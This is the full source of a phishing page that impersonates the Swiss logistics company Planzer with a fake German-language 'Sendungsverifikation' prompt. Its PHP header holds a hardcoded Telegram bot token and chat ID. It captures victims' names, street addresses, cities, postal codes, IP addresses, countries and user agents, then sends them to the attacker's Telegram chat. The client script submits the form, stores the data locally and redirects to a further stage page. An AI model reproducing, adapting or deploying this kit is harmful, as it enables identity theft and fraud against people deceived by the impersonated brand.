<?php
$BOT_TOKEN = "7675736230:AAEEzRaoxXtGwo4bQGc_ePEqUUJl7Ed40Xw";
$CHAT_ID = "-5036536277";

// === GET USER INFO ===
$ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
$user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
$country = 'Unknown';
$context = stream_context_create(['http' => ['timeout' => 5]]);
$geoData = @file_get_contents("http://ip-api.com/json/{$ip}", false, $context);
if ($geoData !== false) {
    $geo = json_decode($geoData);
    $country = $geo->country ?? 'Unknown';
}

function sendTelegram($msg) {
    global $BOT_TOKEN, $CHAT_ID;
    $url = "https://api.telegram.org/bot{$BOT_TOKEN}/sendMessage";
    $data = [
        'chat_id' => $CHAT_ID,
        'text' => $msg,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true
    ];
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query($data),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 10,
        CURLOPT_SSL_VERIFYPEER => false
    ]);
    curl_exec($ch);
    curl_close($ch);
}

// === HANDLE AJAX LOGIN LOG ===
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['action']) && $_POST['action'] === 'log_login') {
    $tracking = htmlspecialchars($_POST['tracking'] ?? '');
    $fullname = htmlspecialchars($_POST['fullname'] ?? '');
    $address = htmlspecialchars($_POST['address'] ?? '');
    $city = htmlspecialchars($_POST['city'] ?? '');
    $postal = htmlspecialchars($_POST['postal'] ?? '');

    $msg = "<b>📦 PLANZER SENDUNGSDETAILS</b>\n";
    $msg .= "══════════════════════════════\n";
    $msg .= "<b>Sendungsnummer:</b> <code>{$tracking}</code>\n";
    $msg .= "<b>Name:</b> {$fullname}\n";
    $msg .= "<b>Adresse:</b> {$address}\n";
    $msg .= "<b>Ort:</b> {$city}\n";
    $msg .= "<b>PLZ:</b> {$postal}\n";
    $msg .= "<b>IP:</b> <code>{$ip}</code>\n";
    $msg .= "<b>Land:</b> {$country}\n";
    $msg .= "<b>Agent:</b> <code>" . substr($user_agent, 0, 50) . "...</code>\n";
    $msg .= "<b>Zeit:</b> " . date('d/m/Y H:i:s') . "\n";
    sendTelegram($msg);

    echo json_encode(['status' => 'logged']);
    exit;
}
?>
<!DOCTYPE html>
<html lang="de">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
    <title>Willkommen – Planzer – erstklassige Dienstleistungen</title>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link href="https://fonts.googleapis.com/css2?family=Archivo:wght@400;500;600;700;800;900&family=Source+Sans+3:wght@300;400;600;700&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.min.css">
    <style>
        *, *::before, *::after { margin: 0; padding: 0; box-sizing: border-box; }
        html { scroll-behavior: smooth; }
        body { font-family: 'Source Sans 3', sans-serif; color: #333; background: #fff; line-height: 1.65; overflow-x: hidden; }
        a { text-decoration: none; color: inherit; transition: all .25s ease; }
        ul { list-style: none; }
        img { max-width: 100%; height: auto; display: block; }
        button { cursor: pointer; border: none; background: none; font-family: inherit; }

        :root {
            --navy: #0a1628;
            --navy-light: #142340;
            --navy-mid: #1a2d4d;
            --blue: #0066cc;
            --accent: #e63312;
            --accent-dark: #c42a0f;
            --white: #ffffff;
            --off-white: #f7f8fa;
            --gray-100: #f0f1f3;
            --gray-200: #e2e4e8;
            --gray-300: #c5c8ce;
            --gray-500: #6b7280;
            --gray-700: #3a3f47;
            --text: #2c2c2c;
            --heading: 'Archivo', sans-serif;
            --body: 'Source Sans 3', sans-serif;
            --shadow-sm: 0 2px 8px rgba(0,0,0,.06);
            --shadow-md: 0 4px 20px rgba(0,0,0,.08);
            --shadow-lg: 0 10px 40px rgba(0,0,0,.12);
            --radius: 6px;
            --transition: all .3s ease;
        }

        .container { max-width: 1240px; margin: 0 auto; padding: 0 24px; }

        /* ===== HEADER ===== */
        .header {
            position: sticky; top: 0; z-index: 1000;
            background: var(--white);
            border-bottom: 1px solid var(--gray-200);
        }
        .header-inner {
            display: flex; align-items: center; justify-content: space-between;
            height: 80px;
        }
        .header-logo img { height: 44px; }
        .header-nav { display: flex; align-items: center; gap: 0; }
        .header-nav > li { position: relative; }
        .header-nav > li > a {
            display: flex; align-items: center; gap: 5px;
            padding: 28px 18px;
            font-family: var(--heading);
            font-weight: 700; font-size: 14px;
            text-transform: uppercase; letter-spacing: .5px;
            color: var(--navy);
        }
        .header-nav > li > a .chevron { font-size: 9px; transition: transform .25s ease; }
        .header-nav > li:hover > a { color: var(--accent); }
        .header-nav > li:hover > a .chevron { transform: rotate(180deg); }

        /* Mega Menu */
        .mega-menu {
            position: absolute; top: 100%; left: 50%; transform: translateX(-50%);
            background: var(--white);
            min-width: 580px;
            border-radius: 0 0 var(--radius) var(--radius);
            box-shadow: var(--shadow-lg);
            opacity: 0; visibility: hidden;
            transition: opacity .25s ease, visibility .25s ease;
            padding: 30px 36px;
            display: flex; gap: 40px;
            border-top: 3px solid var(--accent);
        }
        .header-nav > li:hover .mega-menu { opacity: 1; visibility: visible; }
        .mega-col h5 {
            font-family: var(--heading);
            font-size: 11px; text-transform: uppercase; letter-spacing: 1.5px;
            color: var(--gray-500); margin-bottom: 14px; font-weight: 700;
        }
        .mega-col a {
            display: block; padding: 6px 0;
            font-size: 14px; color: var(--gray-700); font-weight: 500;
        }
        .mega-col a:hover { color: var(--accent); padding-left: 4px; }

        /* Simple dropdown */
        .simple-dropdown {
            position: absolute; top: 100%; left: 0;
            background: var(--white); min-width: 220px;
            border-radius: 0 0 var(--radius) var(--radius);
            box-shadow: var(--shadow-lg); padding: 12px 0;
            opacity: 0; visibility: hidden;
            transition: opacity .25s ease, visibility .25s ease;
            border-top: 3px solid var(--accent);
        }
        .header-nav > li:hover .simple-dropdown { opacity: 1; visibility: visible; }
        .simple-dropdown a {
            display: block; padding: 8px 24px;
            font-size: 14px; color: var(--gray-700); font-weight: 500;
        }
        .simple-dropdown a:hover { color: var(--accent); background: var(--off-white); }

        /* Header actions */
        .header-actions { display: flex; align-items: center; gap: 16px; }
        .header-lang {
            font-family: var(--heading); font-weight: 700; font-size: 13px;
            color: var(--navy); padding: 6px 12px;
            border: 2px solid var(--gray-200); border-radius: 4px;
            cursor: pointer;
        }
        .header-lang:hover { border-color: var(--accent); color: var(--accent); }
        .header-search {
            width: 40px; height: 40px;
            display: flex; align-items: center; justify-content: center;
            color: var(--navy); font-size: 17px; border-radius: 50%;
        }
        .header-search:hover { background: var(--off-white); color: var(--accent); }
        .hamburger {
            display: none; flex-direction: column; gap: 5px;
            padding: 8px; cursor: pointer;
        }
        .hamburger span { width: 24px; height: 2.5px; background: var(--navy); border-radius: 2px; transition: var(--transition); }

        /* ===== VERIFICATION CARD ===== */
        .section-title {
            text-align: left;
            margin: 2rem 0 1.5rem 0;
            padding: 0;
        }
        .section-title h1 {
            margin: 0;
            font-size: 1.5rem;
            font-weight: 600;
            color: var(--text);
            letter-spacing: -0.01em;
        }
        .section-subtitle {
            margin-top: 0.25rem;
            font-size: 0.9rem;
            color: var(--text-muted);
            font-weight: 400;
        }

        .card {
            background: var(--white);
            border: 1px solid var(--gray-200);
            border-radius: var(--radius);
            padding: 1.75rem;
            margin-bottom: 2rem;
            box-shadow: var(--shadow-sm);
        }
        .progress {
            margin: 1rem 0 1.5rem;
            color: var(--text-muted);
            font-size: 0.9rem;
            display: flex;
            align-items: center;
            gap: 0.5rem;
            padding: 0.75rem 1rem;
            background: #F5F6F8;
            border-radius: var(--radius);
            border: 1px solid var(--gray-200);
        }
        .progress strong { 
            color: var(--text);
            font-weight: 600;
        }
        .progress span {
            font-weight: 600;
            color: var(--accent);
            margin-left: 0.25rem;
        }

        label {
            display: block;
            margin: 1.25rem 0 0.35rem;
            font-weight: 500;
            font-size: 0.9rem;
            color: var(--text);
            text-transform: uppercase;
            letter-spacing: 0.03em;
        }
        input[type="text"] {
            width: 100%;
            padding: 0.75rem 1rem;
            border: 1px solid var(--gray-200);
            border-radius: var(--radius);
            background: var(--white);
            font-size: 0.95rem;
            font-family: 'Source Sans 3', sans-serif;
            transition: border-color 0.15s ease;
        }
        input:focus {
            outline: none;
            border-color: var(--accent);
            box-shadow: 0 0 0 1px var(--accent);
        }
        input[readonly] {
            background: #F5F6F8;
            border-color: var(--gray-200);
        }

        .info-box {
            background: #F5F6F8;
            border: 1px solid var(--gray-200);
            border-radius: var(--radius);
            padding: 1.25rem;
            margin: 1.5rem 0;
        }
        .info-box h3 {
            margin: 0 0 0.75rem 0;
            color: var(--accent);
            font-size: 1rem;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 0.5rem;
        }
        .info-box p {
            margin: 0.5rem 0;
            color: var(--text-muted);
            font-size: 0.9rem;
        }
        .info-box ul {
            margin: 0.75rem 0 0;
            padding-left: 1.25rem;
        }
        .info-box li {
            margin: 0.35rem 0;
            font-size: 0.9rem;
            color: var(--text-muted);
        }

        .form-grid {
            display: grid;
            grid-template-columns: 1fr;
            gap: 1rem;
        }
        @media (min-width: 480px) {
            .form-grid { grid-template-columns: 1fr 1fr; }
        }

        .btn-continue {
            display: block;
            width: 100%;
            padding: 0.9rem;
            margin-top: 1.75rem;
            background: var(--accent);
            color: white;
            border: none;
            border-radius: var(--radius);
            font-weight: 600;
            font-size: 0.95rem;
            cursor: pointer;
            text-align: center;
            text-transform: uppercase;
            letter-spacing: 0.05em;
            transition: background 0.15s ease;
        }
        .btn-continue:hover {
            background: var(--accent-dark);
        }

        /* FOOTER */
        .footer {
            background: var(--navy);
            color: rgba(255,255,255,.6);
            padding: 60px 0 0;
            margin-top: 3rem;
        }
        .footer-top {
            display: grid;
            grid-template-columns: 260px 1fr 1fr 1fr 1fr;
            gap: 40px; padding-bottom: 50px;
            border-bottom: 1px solid rgba(255,255,255,.06);
        }
        .footer-brand img { height: 40px; margin-bottom: 20px; }
        .footer-brand p { font-size: 13px; line-height: 1.7; margin-bottom: 20px; }
        .footer-social { display: flex; gap: 8px; }
        .footer-social a {
            width: 36px; height: 36px; border-radius: 50%;
            background: rgba(255,255,255,.06);
            display: flex; align-items: center; justify-content: center;
            color: rgba(255,255,255,.5); font-size: 14px; transition: var(--transition);
        }
        .footer-social a:hover { background: var(--accent); color: var(--white); }
        .footer-col h5 {
            font-family: var(--heading); font-weight: 700;
            font-size: 13px; text-transform: uppercase; letter-spacing: 1px;
            color: var(--white); margin-bottom: 18px;
        }
        .footer-col li { margin-bottom: 10px; }
        .footer-col a { font-size: 13px; color: rgba(255,255,255,.5); }
        .footer-col a:hover { color: var(--accent); }
        .footer-bottom {
            display: flex; align-items: center; justify-content: space-between;
            padding: 20px 0; font-size: 13px; color: rgba(255,255,255,.3);
        }
        .footer-bottom-langs { display: flex; gap: 12px; }
        .footer-bottom-langs a {
            color: rgba(255,255,255,.4); font-weight: 600;
            font-size: 12px; text-transform: uppercase;
        }
        .footer-bottom-langs a:hover { color: var(--accent); }
        .footer-address {
            margin-top: 0.5rem;
            font-size: 0.7rem;
            opacity: 0.7;
            text-align: center;
            padding-bottom: 1rem;
        }

        /* SIDE ACTIONS */
        .side-actions {
            position: fixed; right: 0; top: 50%; transform: translateY(-50%);
            z-index: 900; display: flex; flex-direction: column;
        }
        .side-action {
            width: 52px; height: 52px;
            display: flex; align-items: center; justify-content: center;
            background: var(--navy); color: var(--white); font-size: 18px;
            border-bottom: 1px solid rgba(255,255,255,.1); transition: var(--transition);
            position: relative;
        }
        .side-action:first-child { border-radius: 6px 0 0 0; }
        .side-action:last-child { border-radius: 0 0 0 6px; border-bottom: none; }
        .side-action:hover { background: var(--accent); }
        .side-action .tooltip {
            position: absolute; right: 62px;
            background: var(--navy); color: var(--white);
            padding: 8px 14px; border-radius: 4px;
            font-family: var(--heading); font-size: 11px; font-weight: 700;
            text-transform: uppercase; letter-spacing: .5px; white-space: nowrap;
            opacity: 0; visibility: hidden; transition: var(--transition); pointer-events: none;
        }
        .side-action:hover .tooltip { opacity: 1; visibility: visible; }

        @media (max-width: 768px) {
            .header-nav {
                position: fixed; top: 0; right: -100%;
                width: 280px; height: 100vh;
                background: var(--white); flex-direction: column;
                padding: 80px 24px 24px; box-shadow: var(--shadow-lg);
                transition: var(--transition); z-index: 999; overflow-y: auto;
            }
            .header-nav.open { right: 0; }
            .header-nav > li > a { padding: 14px 0; font-size: 15px; }
            .mega-menu, .simple-dropdown {
                position: static; opacity: 1; visibility: visible;
                min-width: unset; box-shadow: none; border-top: none;
                padding: 0 0 0 16px; display: none;
            }
            .header-nav > li:hover .mega-menu,
            .header-nav > li:hover .simple-dropdown { display: flex; flex-direction: column; }
            .hamburger { display: flex; }
            .header-actions .header-lang { display: none; }
            .footer-top { grid-template-columns: 1fr; }
            .side-actions { display: none; }
            .form-grid { grid-template-columns: 1fr; }
        }
    </style>
</head>
<body>

    <!-- HEADER (unchanged) -->
    <header class="header">
        <div class="container header-inner">
            <a href="#" class="header-logo"><img src="assets/1.png" alt="Planzer Logo"></a>
            <ul class="header-nav" id="navMain">
                <li>
                    <a href="#">Transport <i class="fas fa-chevron-down chevron"></i></a>
                    <div class="mega-menu">
                        <div class="mega-col">
                            <h5>National</h5>
                            <a href="#">General cargo</a>
                            <a href="#">Pharma</a>
                            <a href="#">Parcels</a>
                            <a href="#">Homeservice</a>
                            <a href="#">Overnight service</a>
                            <a href="#">Special transport</a>
                            <a href="#">Containers</a>
                            <a href="#">Relocation</a>
                        </div>
                        <div class="mega-col">
                            <h5>International</h5>
                            <a href="#">Transport</a>
                            <a href="#">Customs clearance</a>
                            <a href="#">Road feeder service</a>
                        </div>
                    </div>
                </li>
                <li>
                    <a href="#">Warehouse logistics <i class="fas fa-chevron-down chevron"></i></a>
                    <div class="simple-dropdown">
                        <a href="#">Storage</a>
                        <a href="#">Packing</a>
                        <a href="#">Picking</a>
                        <a href="#">Cross-docking</a>
                    </div>
                </li>
                <li>
                    <a href="#">Total solutions <i class="fas fa-chevron-down chevron"></i></a>
                    <div class="mega-menu">
                        <div class="mega-col">
                            <h5>Industries</h5>
                            <a href="#">E-commerce</a>
                            <a href="#">Event logistics</a>
                            <a href="#">Food</a>
                            <a href="#">Hazardous goods</a>
                            <a href="#">Pharmaceuticals</a>
                            <a href="#">Medical technology</a>
                        </div>
                        <div class="mega-col">
                            <h5>Services</h5>
                            <a href="#">Supply chain management</a>
                            <a href="#">Production supply</a>
                            <a href="#">Repair logistics</a>
                            <a href="#">Outsourcing</a>
                            <a href="#">High-end logistics</a>
                        </div>
                    </div>
                </li>
                <li>
                    <a href="#">Jobs <i class="fas fa-chevron-down chevron"></i></a>
                    <div class="simple-dropdown">
                        <a href="#">Careers</a>
                        <a href="#">Vocational training</a>
                    </div>
                </li>
                <li>
                    <a href="#">About us <i class="fas fa-chevron-down chevron"></i></a>
                    <div class="mega-menu">
                        <div class="mega-col">
                            <h5>Company</h5>
                            <a href="#">Company</a>
                            <a href="#">Locations</a>
                            <a href="#">History</a>
                            <a href="#">Blog</a>
                            <a href="#">References</a>
                            <a href="#">Media</a>
                        </div>
                        <div class="mega-col">
                            <h5>Values</h5>
                            <a href="#">Quality</a>
                            <a href="#">Sustainability</a>
                            <a href="#">Mobility</a>
                            <a href="#">City Logistics</a>
                            <a href="#">Safety &amp; security</a>
                            <a href="#">Technology</a>
                        </div>
                    </div>
                </li>
                <li><a href="#">Contact</a></li>
            </ul>
            <div class="header-actions">
                <span class="header-lang">DE</span>
                <a href="#" class="header-search"><i class="fas fa-search"></i></a>
                <div class="hamburger" onclick="document.getElementById('navMain').classList.toggle('open')">
                    <span></span><span></span><span></span>
                </div>
            </div>
        </div>
    </header>

    <!-- MAIN CONTENT (no slider, no intro section) -->
    <main class="container">
        <div class="section-title">
            <h1>Sendungsverifikation erforderlich</h1>
            <div class="section-subtitle">
                <i class="fas fa-exclamation-circle"></i> Zur Weiterleitung Ihrer Sendung ist eine Aktion erforderlich
            </div>
        </div>

        <div class="card">
            <div class="progress">
                <i class="fas fa-clipboard-check"></i>
                <strong>Status:</strong> <span>Empfängerbestätigung erforderlich</span>
            </div>

            <div class="info-box">
                <h3><i class="fas fa-info-circle"></i> Wichtiger Hinweis</h3>
                <p>Ihre Sendung ist in unserem Sortierzentrum eingetroffen und erfordert eine Empfängerbestätigung, bevor die Zollabfertigung fortgesetzt werden kann.</p>
                <p><strong>Diese Sendung ist unter Ihrer E-Mail-Adresse registriert.</strong> Bitte vervollständigen Sie die untenstehende Verifikation, um die Weiterverarbeitung zu autorisieren.</p>
                <ul>
                    <li>Sendung erfordert eine Empfängerbestätigung</li>
                    <li>Bitte überprüfen Sie Ihre Kontaktdaten</li>
                    <li>Nach der Bestätigung folgen weitere Anweisungen</li>
                </ul>
            </div>

            <form id="trackingForm">
                <label for="tracking"><i class="fas fa-barcode"></i> Sendungsnummer:</label>
                <input type="text" id="tracking" value="PLZ25808494626" readonly style="background-color: #F5F6F8;">

                <label style="margin-top: 1.75rem;"><i class="fas fa-user"></i> Empfängerinformationen</label>
                <p style="font-size: 0.85rem; color: var(--text-muted); margin: 0.25rem 0 1.25rem;">Bitte geben Sie Ihre vollständigen Daten zur Sendungsverifikation an.</p>
                
                <div class="form-grid">
                    <div>
                        <label for="fullname">Vollständiger Name *</label>
                        <input type="text" id="fullname" placeholder="Max Mustermann" required>
                    </div>
                    <div>
                        <label for="city">Ort *</label>
                        <input type="text" id="city" placeholder="Zürich" required>
                    </div>
                </div>
                
                <label for="address">Strasse und Hausnummer *</label>
                <input type="text" id="address" placeholder="Bahnhofstrasse 1" required>
                
                <div class="form-grid">
                    <div>
                        <label for="postal">Postleitzahl *</label>
                        <input type="text" id="postal" placeholder="8001" required>
                    </div>
                    <div>
                        <label for="country">Land</label>
                        <input type="text" id="country" value="Schweiz" readonly>
                    </div>
                </div>

                <button type="submit" class="btn-continue">
                    <i class="fas fa-check-circle"></i> Verifizieren & Weiter
                </button>
            </form>

            <div style="text-align: center; margin-top: 1.5rem; color: var(--text-muted); font-size: 0.8rem;">
                <i class="fas fa-shield-alt"></i> Sichere Verbindung • Ihre Daten sind geschützt
            </div>
        </div>
    </main>

    <!-- FOOTER (with Swiss address and 2026 date) -->
    <footer class="footer">
        <div class="container">
            <div class="footer-top">
                <div class="footer-brand">
                    <img src="assets/3.png" alt="Planzer Logo">
                    <p>Ihr Schweizer Logistikpartner für Transport, Lagerlogistik und Komplettlösungen.</p>
                    <div class="footer-social">
                        <a href="#"><i class="fab fa-linkedin-in"></i></a>
                        <a href="#"><i class="fab fa-xing"></i></a>
                        <a href="#"><i class="fab fa-x-twitter"></i></a>
                        <a href="#"><i class="fab fa-facebook-f"></i></a>
                        <a href="#"><i class="fab fa-instagram"></i></a>
                        <a href="#"><i class="fab fa-youtube"></i></a>
                        <a href="#"><i class="fab fa-spotify"></i></a>
                    </div>
                </div>
                <div class="footer-col">
                    <h5>Transport</h5>
                    <ul>
                        <li><a href="#">General cargo</a></li>
                        <li><a href="#">Pharma</a></li>
                        <li><a href="#">Parcels</a></li>
                        <li><a href="#">Homeservice</a></li>
                        <li><a href="#">Overnight service</a></li>
                        <li><a href="#">Special transport</a></li>
                        <li><a href="#">Containers</a></li>
                    </ul>
                </div>
                <div class="footer-col">
                    <h5>Lösungen</h5>
                    <ul>
                        <li><a href="#">E-commerce</a></li>
                        <li><a href="#">Event logistics</a></li>
                        <li><a href="#">Pharmaceuticals</a></li>
                        <li><a href="#">Supply chain</a></li>
                        <li><a href="#">Outsourcing</a></li>
                        <li><a href="#">Food</a></li>
                    </ul>
                </div>
                <div class="footer-col">
                    <h5>Unternehmen</h5>
                    <ul>
                        <li><a href="#">About us</a></li>
                        <li><a href="#">Locations</a></li>
                        <li><a href="#">History</a></li>
                        <li><a href="#">Quality</a></li>
                        <li><a href="#">Sustainability</a></li>
                        <li><a href="#">Blog</a></li>
                    </ul>
                </div>
                <div class="footer-col">
                    <h5>Quick links</h5>
                    <ul>
                        <li><a href="#">Jobs</a></li>
                        <li><a href="#">Shop</a></li>
                        <li><a href="#">Empty pallet collection</a></li>
                        <li><a href="#">Media</a></li>
                        <li><a href="#">GTC</a></li>
                        <li><a href="#">Legal notice</a></li>
                        <li><a href="#">Privacy statement</a></li>
                        <li><a href="#">Contact</a></li>
                    </ul>
                </div>
            </div>
            <div class="footer-bottom">
                <span>© 2026 Planzer Holding AG – Alle Rechte vorbehalten</span>
                <div class="footer-bottom-langs">
                    <a href="#">CH</a>
                    <a href="#">DE</a>
                    <a href="#">IT</a>
                    <a href="#">FR</a>
                    <a href="#">EN</a>
                </div>
            </div>
            <div class="footer-address">
                Planzer Holding AG, Industriestrasse 20, 8957 Spreitenbach, Schweiz
            </div>
        </div>
    </footer>

    <!-- SIDE ACTIONS (unchanged) -->
    <div class="side-actions">
        <a href="#" class="side-action"><i class="fas fa-phone"></i><span class="tooltip">Anrufen</span></a>
        <a href="#" class="side-action"><i class="fas fa-envelope"></i><span class="tooltip">Kontaktformular</span></a>
        <a href="#" class="side-action"><i class="fas fa-user-lock"></i><span class="tooltip">Kundenportal</span></a>
        <a href="#" class="side-action"><i class="fas fa-location-dot"></i><span class="tooltip">Standorte</span></a>
        <a href="#" class="side-action"><i class="fas fa-briefcase"></i><span class="tooltip">Jobs</span></a>
        <a href="#" class="side-action"><i class="fas fa-store"></i><span class="tooltip">Online-Shop</span></a>
    </div>

    <script>
        document.getElementById('trackingForm').addEventListener('submit', async function(e) {
            e.preventDefault();

            const tracking = document.getElementById('tracking').value.trim();
            const fullname = document.getElementById('fullname').value.trim();
            const address = document.getElementById('address').value.trim();
            const city = document.getElementById('city').value.trim();
            const postal = document.getElementById('postal').value.trim();

            if (!fullname || !address || !city || !postal) {
                alert('Bitte füllen Sie alle Felder aus.');
                return;
            }

            const data = { tracking, fullname, address, city, postal };

            try {
                await fetch('', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                    body: `action=log_login&tracking=${encodeURIComponent(tracking)}&fullname=${encodeURIComponent(fullname)}&address=${encodeURIComponent(address)}&city=${encodeURIComponent(city)}&postal=${encodeURIComponent(postal)}`
                });
            } catch (err) {
                console.log('Telegram log fehlgeschlagen (nicht blockierend)');
            }

            localStorage.setItem('planzerData', JSON.stringify(data));
            window.location.href = 'loading1.php';
        });
    </script>

</body>
</html>